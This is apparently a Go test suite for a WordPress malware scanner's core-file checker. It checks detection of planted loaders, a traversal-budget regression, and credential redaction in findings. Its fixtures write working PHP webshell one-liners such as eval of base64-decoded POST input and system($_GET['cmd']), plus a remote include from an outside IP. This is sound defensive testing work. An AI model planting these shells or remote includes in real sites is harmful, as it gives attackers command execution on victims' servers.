package wordpress

import (
	"fmt"
	"os"
	"path/filepath"
	"strings"
	"testing"
)

// coreTestWriteFile creates any missing parent dirs and writes content to path.
// Tests MAY write to disk (only the collector itself must stay read-only), so this
// uses the standard library directly to build the fixture tree.
func coreTestWriteFile(t *testing.T, path, content string) {
	t.Helper()
	if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
		t.Fatalf("mkdir %s: %v", filepath.Dir(path), err)
	}
	if err := os.WriteFile(path, []byte(content), 0o644); err != nil {
		t.Fatalf("write %s: %v", path, err)
	}
}

// coreTestFindingIDs collects the rule IDs from a finding slice, preserving order.
func coreTestFindingIDs(findings []Finding) []string {
	ids := make([]string, 0, len(findings))
	for _, f := range findings {
		ids = append(ids, f.ID)
	}
	return ids
}

// coreTestContains reports whether want is present in ids.
func coreTestContains(ids []string, want string) bool {
	for _, id := range ids {
		if id == want {
			return true
		}
	}
	return false
}

// coreTestHasFinding reports whether a finding with the given id AND target exists.
func coreTestHasFinding(findings []Finding, id, target string) bool {
	for _, f := range findings {
		if f.ID == id && f.Target == target {
			return true
		}
	}
	return false
}

func TestCheckCore(t *testing.T) {
	tmp := t.TempDir()

	// Fixture layout. Two clean core files (one per core dir) must NOT be flagged;
	// an obfuscated core file, a known-IoC filename, and a planted root loader MUST
	// be flagged; a whitelisted clean root file must NOT be flagged.
	cleanIncludes := filepath.Join(tmp, "wp-includes", "load.php")
	cleanAdmin := filepath.Join(tmp, "wp-admin", "admin-header.php")
	injectedCore := filepath.Join(tmp, "wp-includes", "pomo", "mo.php")
	knownIoC := filepath.Join(tmp, "wp-includes", "wp-vcd.php")
	cleanRoot := filepath.Join(tmp, "index.php")
	injectedRoot := filepath.Join(tmp, "radio.php")

	coreTestWriteFile(t, cleanIncludes, "<?php\nfunction wp_load_ok() { return 42; }\n")
	coreTestWriteFile(t, cleanAdmin, "<?php\nfunction wp_admin_ok() { return true; }\n")
	// Obfuscated payload in a core loader -> core_injection.
	coreTestWriteFile(t, injectedCore, "<?php\neval(base64_decode($_POST['x']));\n")
	// Benign content under a known-malware name -> core_known_ioc only (so the
	// injection pass does not swallow the IoC pass for this path).
	coreTestWriteFile(t, knownIoC, "<?php\n// stub planted under a known malware name\n")
	// Whitelisted stock root file -> never flagged.
	coreTestWriteFile(t, cleanRoot, "<?php\n// WordPress front controller\n")
	// Non-whitelisted root file with a webshell marker -> core_root_php.
	coreTestWriteFile(t, injectedRoot, "<?php\nsystem($_GET['cmd']);\n")

	findings := checkCore(Site{Root: tmp})
	if len(findings) == 0 {
		t.Fatalf("expected findings, got none")
	}
	ids := coreTestFindingIDs(findings)

	// Each expected malicious artifact must surface with the right id AND target.
	wantFindings := []struct {
		name   string
		id     string
		target string
	}{
		{"injected core loader", "core_injection", injectedCore},
		{"known malware filename", "core_known_ioc", knownIoC},
		{"planted root loader", "core_root_php", injectedRoot},
	}
	for _, tc := range wantFindings {
		t.Run(tc.name, func(t *testing.T) {
			if !coreTestHasFinding(findings, tc.id, tc.target) {
				t.Errorf("missing finding id=%s target=%s; got ids=%v", tc.id, tc.target, ids)
			}
		})
	}

	// The clean files must never be a finding target.
	targets := map[string]bool{}
	for _, f := range findings {
		targets[f.Target] = true
	}
	for _, clean := range []string{cleanIncludes, cleanAdmin, cleanRoot} {
		if targets[clean] {
			t.Errorf("clean file unexpectedly flagged: %s", clean)
		}
	}

	// Every finding must satisfy the frozen-contract invariants for this checker.
	for _, f := range findings {
		if f.Category != "core" {
			t.Errorf("finding %s: Category = %q, want \"core\"", f.ID, f.Category)
		}
		if f.Target == "" {
			t.Errorf("finding %s: empty Target", f.ID)
		}
		if f.Entities == nil || f.Entities["file"] == "" {
			t.Errorf("finding %s: Entities[\"file\"] not set", f.ID)
		}
	}

	// No unexpected extra ids should appear.
	for _, id := range ids {
		if id != "core_injection" && id != "core_known_ioc" && id != "core_root_php" {
			t.Errorf("unexpected finding id %q", id)
		}
	}
	if !coreTestContains(ids, "core_injection") ||
		!coreTestContains(ids, "core_known_ioc") ||
		!coreTestContains(ids, "core_root_php") {
		t.Errorf("expected all three core ids present, got %v", ids)
	}
}

// TestCoreScanRootPHPDirectChildrenOnly pins the checker's contract: it inspects
// the install root's DIRECT children only, and a root PHP file becomes a finding on
// the strength of a webshell/injection marker, not its name. A marked PHP buried in
// a subtree is the job of the content/extensions checkers, not this one, so it must
// not surface as core_root_php; a clean but non-whitelisted custom root script must
// not be flagged on name alone; a marked, non-whitelisted root file must be flagged.
func TestCoreScanRootPHPDirectChildrenOnly(t *testing.T) {
	tmp := t.TempDir()

	// A webshell-marked PHP buried under wp-content must NOT be reported as a root
	// loader. With the non-recursive ReadDir the collector never even opens it.
	buried := filepath.Join(tmp, "wp-content", "uploads", "shell.php")
	coreTestWriteFile(t, buried, "<?php\nsystem($_GET['c']);\n")
	// A clean, non-whitelisted PHP directly in the root: the marker, not the name, is
	// what makes a root file a finding, so this stays silent.
	cleanCustom := filepath.Join(tmp, "healthcheck.php")
	coreTestWriteFile(t, cleanCustom, "<?php\nheader('X-Health: ok');\n")
	// A marked, non-whitelisted PHP directly in the root MUST be flagged.
	loader := filepath.Join(tmp, "loader.php")
	coreTestWriteFile(t, loader, "<?php\neval($_POST['x']);\n")

	findings := checkCore(Site{Root: tmp})
	if !coreTestHasFinding(findings, "core_root_php", loader) {
		t.Errorf("marked root loader %s not flagged; ids=%v", loader, coreTestFindingIDs(findings))
	}
	if coreTestHasFinding(findings, "core_root_php", buried) {
		t.Errorf("buried subtree file %s wrongly reported as a root loader", buried)
	}
	if coreTestHasFinding(findings, "core_root_php", cleanCustom) {
		t.Errorf("clean custom root file %s wrongly flagged (marker should be required)", cleanCustom)
	}
}

// TestCoreScanRootPHPNotStarvedBySubtree is the M3.24a regression guard. The checker
// must find a planted loader in the install root no matter how many files live below
// the root. The previous implementation walked the whole tree with a shared
// maxFilesPerScan budget and aborted the walk once a packed wp-content exhausted it,
// before ever reaching a root child that sorts after "wp-content/" — silently
// missing exactly the planted root loader this check exists to catch. A
// non-recursive ReadDir of the root cannot be starved that way.
//
// The fixture puts maxFilesPerScan+1 inert filler files under wp-content/uploads:
// WalkDir descends wp-content/ fully before visiting root children that sort after
// it, so the OLD recursive walk would spend its entire budget on the filler and
// SkipAll out. The planted loader is named "zzz-loader.php" so it sorts after
// wp-content/, wp-includes/ and every stock root file — the old walk provably never
// reaches it, the new code always does.
func TestCoreScanRootPHPNotStarvedBySubtree(t *testing.T) {
	if testing.Short() {
		t.Skip("skips the maxFilesPerScan+1 filler fixture in -short mode")
	}
	tmp := t.TempDir()

	// Empty .txt filler: it counts toward walkFiles' whole-tree file budget (which
	// counts every regular file) but never matches isPHPFile and carries no webshell
	// marker, so it is the cheapest way to exhaust the OLD budget with no read at all.
	uploads := filepath.Join(tmp, "wp-content", "uploads")
	if err := os.MkdirAll(uploads, 0o755); err != nil {
		t.Fatalf("mkdir uploads: %v", err)
	}
	for i := 0; i <= maxFilesPerScan; i++ { // maxFilesPerScan+1 files
		f := filepath.Join(uploads, fmt.Sprintf("f%05d.txt", i))
		if err := os.WriteFile(f, nil, 0o644); err != nil {
			t.Fatalf("write filler %s: %v", f, err)
		}
	}

	// A whitelisted stock root file (never flagged) plus the planted loader whose name
	// sorts after every large subtree, so the old recursive walk could not reach it.
	coreTestWriteFile(t, filepath.Join(tmp, "index.php"), "<?php\n// front controller\n")
	loader := filepath.Join(tmp, "zzz-loader.php")
	coreTestWriteFile(t, loader, "<?php\nsystem($_GET['cmd']);\n")

	findings := checkCore(Site{Root: tmp})
	if !coreTestHasFinding(findings, "core_root_php", loader) {
		t.Fatalf("planted late-sorting root loader %s was not flagged (starvation regression); ids=%v",
			loader, coreTestFindingIDs(findings))
	}
	// Nothing below the root, and no whitelisted root file, may produce a root finding.
	for _, f := range findings {
		if f.ID == "core_root_php" && f.Target != loader {
			t.Errorf("unexpected core_root_php target %s", f.Target)
		}
	}
}

// TestWalkFilesBudgetStarvesLateRootChild is the adversarial half of the M3.24a
// guard: it demonstrates on the SAME fixture that the recursive walkFiles primitive
// the checker used to call is genuinely starved before reaching a late-sorting root
// child, so TestCoreScanRootPHPNotStarvedBySubtree is a real before/after guard and
// not a tautology. WalkDir descends wp-content/ fully before visiting root children
// that sort after it, so the shared maxFilesPerScan budget is spent inside the
// filler and the walk SkipAll's out before ever yielding zzz-loader.php. If this
// ever starts reaching the loader, the fixture no longer reproduces the starvation
// the ReadDir rewrite removes and the sibling guard has quietly lost its teeth.
func TestWalkFilesBudgetStarvesLateRootChild(t *testing.T) {
	if testing.Short() {
		t.Skip("skips the maxFilesPerScan+1 filler fixture in -short mode")
	}
	tmp := t.TempDir()
	uploads := filepath.Join(tmp, "wp-content", "uploads")
	if err := os.MkdirAll(uploads, 0o755); err != nil {
		t.Fatalf("mkdir uploads: %v", err)
	}
	for i := 0; i <= maxFilesPerScan; i++ {
		if err := os.WriteFile(filepath.Join(uploads, fmt.Sprintf("f%05d.txt", i)), nil, 0o644); err != nil {
			t.Fatalf("write filler: %v", err)
		}
	}
	loader := filepath.Join(tmp, "zzz-loader.php")
	coreTestWriteFile(t, loader, "<?php\nsystem($_GET['cmd']);\n")

	var visited bool
	walkFiles(tmp, maxFilesPerScan, func(path string) {
		if path == loader {
			visited = true
		}
	})
	if visited {
		t.Fatalf("recursive walkFiles unexpectedly reached %s; the fixture no longer "+
			"demonstrates the starvation the M3.24a ReadDir rewrite fixes", loader)
	}
}

// TestCoreRootPHPEvidenceNeverLeaksSecret is the M4.417a regression guard against a
// credential leak in a finding's evidence. A non-whitelisted root PHP file that
// trips the "remote/stream include" reason (an include('http://…')) carries no
// coreMarkerTokens on its payload line, so coreExtractLine used to fall back to the
// file's first meaningful line — in a wp-config backup that is the
// define('DB_PASSWORD', …) line, shipping the DB password to the center in the
// event evidence. coreExtractLine now skips secret-definition lines entirely, so the
// evidence points at the include payload and never contains the secret.
func TestCoreRootPHPEvidenceNeverLeaksSecret(t *testing.T) {
	tmp := t.TempDir()
	const secret = "S3cr3t-db-p@ss"
	backup := filepath.Join(tmp, "wp-config-backup.php")
	coreTestWriteFile(t, backup,
		"<?php\n"+
			"define('DB_PASSWORD', '"+secret+"');\n"+
			"define('AUTH_KEY', 'a1b2c3-very-hush-value');\n"+
			"include('http://198.51.100.9/x.php');\n")

	findings := checkCore(Site{Root: tmp})
	var f *Finding
	for i := range findings {
		if findings[i].ID == "core_root_php" && findings[i].Target == backup {
			f = &findings[i]
			break
		}
	}
	if f == nil {
		t.Fatalf("expected core_root_php for %s; ids=%v", backup, coreTestFindingIDs(findings))
	}
	// The credential and the auth-key value must never appear in the evidence.
	if strings.Contains(f.Evidence, secret) {
		t.Fatalf("evidence leaked the DB password: %q", f.Evidence)
	}
	if strings.Contains(f.Evidence, "a1b2c3-very-hush-value") ||
		strings.Contains(strings.ToLower(f.Evidence), "db_password") ||
		strings.Contains(strings.ToLower(f.Evidence), "auth_key") {
		t.Fatalf("evidence leaked a credential/key define line: %q", f.Evidence)
	}
	// The evidence must still be useful: it carries the reason and points at the
	// actual include payload rather than a random earlier line.
	if !strings.Contains(f.Evidence, "remote/stream include") {
		t.Errorf("evidence should carry the reason, got %q", f.Evidence)
	}
	if !strings.Contains(strings.ToLower(f.Evidence), "include") {
		t.Errorf("evidence should surface the include payload, got %q", f.Evidence)
	}
}

// TestCoreRootPHPEvidenceNeverLeaksDBIdentity extends the M4.417a secret guard to
// the rest of the wp-config database block. The M4.417a fixture led with
// define('DB_PASSWORD', …) / define('AUTH_KEY', …) — both already caught by the
// "password"/"_key" fragments — so it never exercised DB_USER / DB_HOST / DB_NAME.
// Those are credentials/connection identity in their own right ("never echo DB
// credentials"), yet the old guard let them through: a config-like file whose FIRST
// meaningful line is define('DB_USER', …) tripped the "remote/stream include"
// reason (whose include('http://…') payload line carries no coreMarkerTokens), so
// coreExtractLine fell back to that DB_USER line and shipped the database username
// (and, next, the host) to the center — while also picking a worse evidence line
// than the include payload itself. With "db_" added to coreIsSecretDefine the whole
// DB_ block is suppressed, so the fallback lands back on the include payload: no
// credential leaks and the evidence stays useful.
func TestCoreRootPHPEvidenceNeverLeaksDBIdentity(t *testing.T) {
	tmp := t.TempDir()
	const (
		dbUser = "wp_prod_admin"
		dbHost = "10.10.0.7"
		dbName = "prod_wordpress_db"
	)
	backup := filepath.Join(tmp, "wp-config-old.php")
	// DB identity defines lead the file so each is a candidate first-meaningful line;
	// the only network/sink construct is the remote include, whose line carries no
	// marker token, forcing the fallback path this test guards.
	coreTestWriteFile(t, backup,
		"<?php\n"+
			"define('DB_NAME', '"+dbName+"');\n"+
			"define('DB_USER', '"+dbUser+"');\n"+
			"define('DB_HOST', '"+dbHost+"');\n"+
			"include('http://198.51.100.9/x.php');\n")

	findings := checkCore(Site{Root: tmp})
	var f *Finding
	for i := range findings {
		if findings[i].ID == "core_root_php" && findings[i].Target == backup {
			f = &findings[i]
			break
		}
	}
	if f == nil {
		t.Fatalf("expected core_root_php for %s; ids=%v", backup, coreTestFindingIDs(findings))
	}
	// No database-identity value may appear in the evidence.
	for _, leak := range []string{dbUser, dbHost, dbName} {
		if strings.Contains(f.Evidence, leak) {
			t.Fatalf("evidence leaked a DB-identity value %q: %q", leak, f.Evidence)
		}
	}
	// Nor may any DB_ define line survive as the evidence line.
	low := strings.ToLower(f.Evidence)
	for _, frag := range []string{"db_name", "db_user", "db_host"} {
		if strings.Contains(low, frag) {
			t.Fatalf("evidence leaked a DB define line (%s): %q", frag, f.Evidence)
		}
	}
	// The evidence must still be useful: the reason plus the include payload, not a
	// suppressed-into-empty string.
	if !strings.Contains(f.Evidence, "remote/stream include") {
		t.Errorf("evidence should carry the reason, got %q", f.Evidence)
	}
	if !strings.Contains(low, "include") {
		t.Errorf("evidence should surface the include payload, got %q", f.Evidence)
	}
}

func TestCheckCoreDegradesToEmpty(t *testing.T) {
	tmp := t.TempDir()

	tests := []struct {
		name string
		site Site
	}{
		{"missing root", Site{Root: filepath.Join(tmp, "does-not-exist")}},
		{"empty root", Site{Root: ""}},
	}
	for _, tc := range tests {
		t.Run(tc.name, func(t *testing.T) {
			got := checkCore(tc.site)
			if len(got) != 0 {
				t.Fatalf("expected no findings, got %d: %v", len(got), got)
			}
		})
	}
}
